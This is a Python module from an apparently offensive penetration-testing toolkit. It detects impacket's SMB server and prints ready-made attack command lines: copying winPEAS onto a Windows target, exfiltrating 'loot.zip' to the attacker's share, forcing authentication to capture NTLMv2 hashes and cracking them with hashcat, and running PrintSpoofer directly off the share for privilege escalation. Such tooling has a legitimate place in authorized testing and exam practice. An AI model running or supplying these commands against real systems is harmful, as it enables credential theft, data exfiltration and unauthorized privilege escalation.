"""impacket-smbserver helper: detect it, then print the exact invocation."""
from __future__ import annotations

import os
import shutil
import subprocess

from . import display as d
from .constants import SMB_NOTE

CANDIDATES = ("impacket-smbserver", "smbserver.py")


def detect() -> tuple[str, str]:
    """Return (path, version_or_reason). Never confuses timeout with absence."""
    for name in CANDIDATES:
        path = shutil.which(name)
        if path:
            return path, _version(path)

    # importable module even if no console script is on PATH
    try:
        import impacket  # noqa: F401
        return "python3 -m impacket.examples.smbserver", "module present, no console script"
    except Exception:
        pass
    return "", "not installed"


def _version(path: str) -> str:
    try:
        r = subprocess.run([path, "-h"], capture_output=True, text=True,
                           encoding="utf-8", errors="replace",
                           timeout=8, shell=False)
    except subprocess.TimeoutExpired:
        return "present (version check timed out)"
    except Exception:
        return "present"
    blob = (r.stdout or "") + (r.stderr or "")
    for line in blob.splitlines():
        if "impacket" in line.lower() and "v" in line.lower():
            return line.strip()[:80]
    return "present"


def print_smb(lhost: str, share: str, root: str, username: str, password: str,
              exam: bool = False) -> None:
    binpath, version = detect()

    d.section("SMB SERVER (impacket)")
    if binpath:
        d.ok(f"impacket found: {binpath}")
        d.kv("version", d.DIM(version))
        cmd = binpath
    else:
        d.bad("impacket not found on PATH")
        d.cmd_block("install", [
            "pipx install impacket",
            "# or: python3 -m pip install --user impacket",
            "# or: sudo apt install python3-impacket",
        ])
        cmd = "impacket-smbserver"

    share_root = os.path.abspath(root)
    user = username or "m"
    pwd = password or "m"

    d.kv("share", f"{share}  →  {share_root}")
    print()

    d.cmd_block("authenticated (use this by default — modern Windows requires it)", [
        f"{cmd} {share} {share_root} -smb2support -username {user} -password {pwd}",
        "# on the Windows target:",
        f"net use \\\\{lhost}\\{share} /user:{user} {pwd}",
        f"copy \\\\{lhost}\\{share}\\winPEASx64.exe C:\\Windows\\Temp\\",
        f"copy C:\\Windows\\Temp\\loot.zip \\\\{lhost}\\{share}\\",
    ])

    if not exam:
        d.cmd_block("anonymous (older targets / Linux clients only)", [
            f"{cmd} {share} {share_root} -smb2support",
            f"smbclient //{lhost}/{share} -N",
            f"mount -t cifs //{lhost}/{share} /mnt -o guest,vers=3.0",
        ])

        d.cmd_block("capture NTLMv2 instead of serving files", [
            f"{cmd} {share} {share_root} -smb2support",
            "# then force the target to authenticate:",
            f"# dir \\\\{lhost}\\{share}   →  hash lands in the smbserver output",
            "# crack: hashcat -m 5600 hash.txt rockyou.txt",
            "# (responder does the same on a wider set of protocols)",
        ])

        d.cmd_block("run a binary straight off the share (no drop to disk)", [
            f"\\\\{lhost}\\{share}\\PrintSpoofer64.exe -i -c cmd",
            f"# note: needs the share mounted with credentials on 2019+",
        ])

    print(f"\n  {d.YEL('note:')} {d.DIM(SMB_NOTE)}")
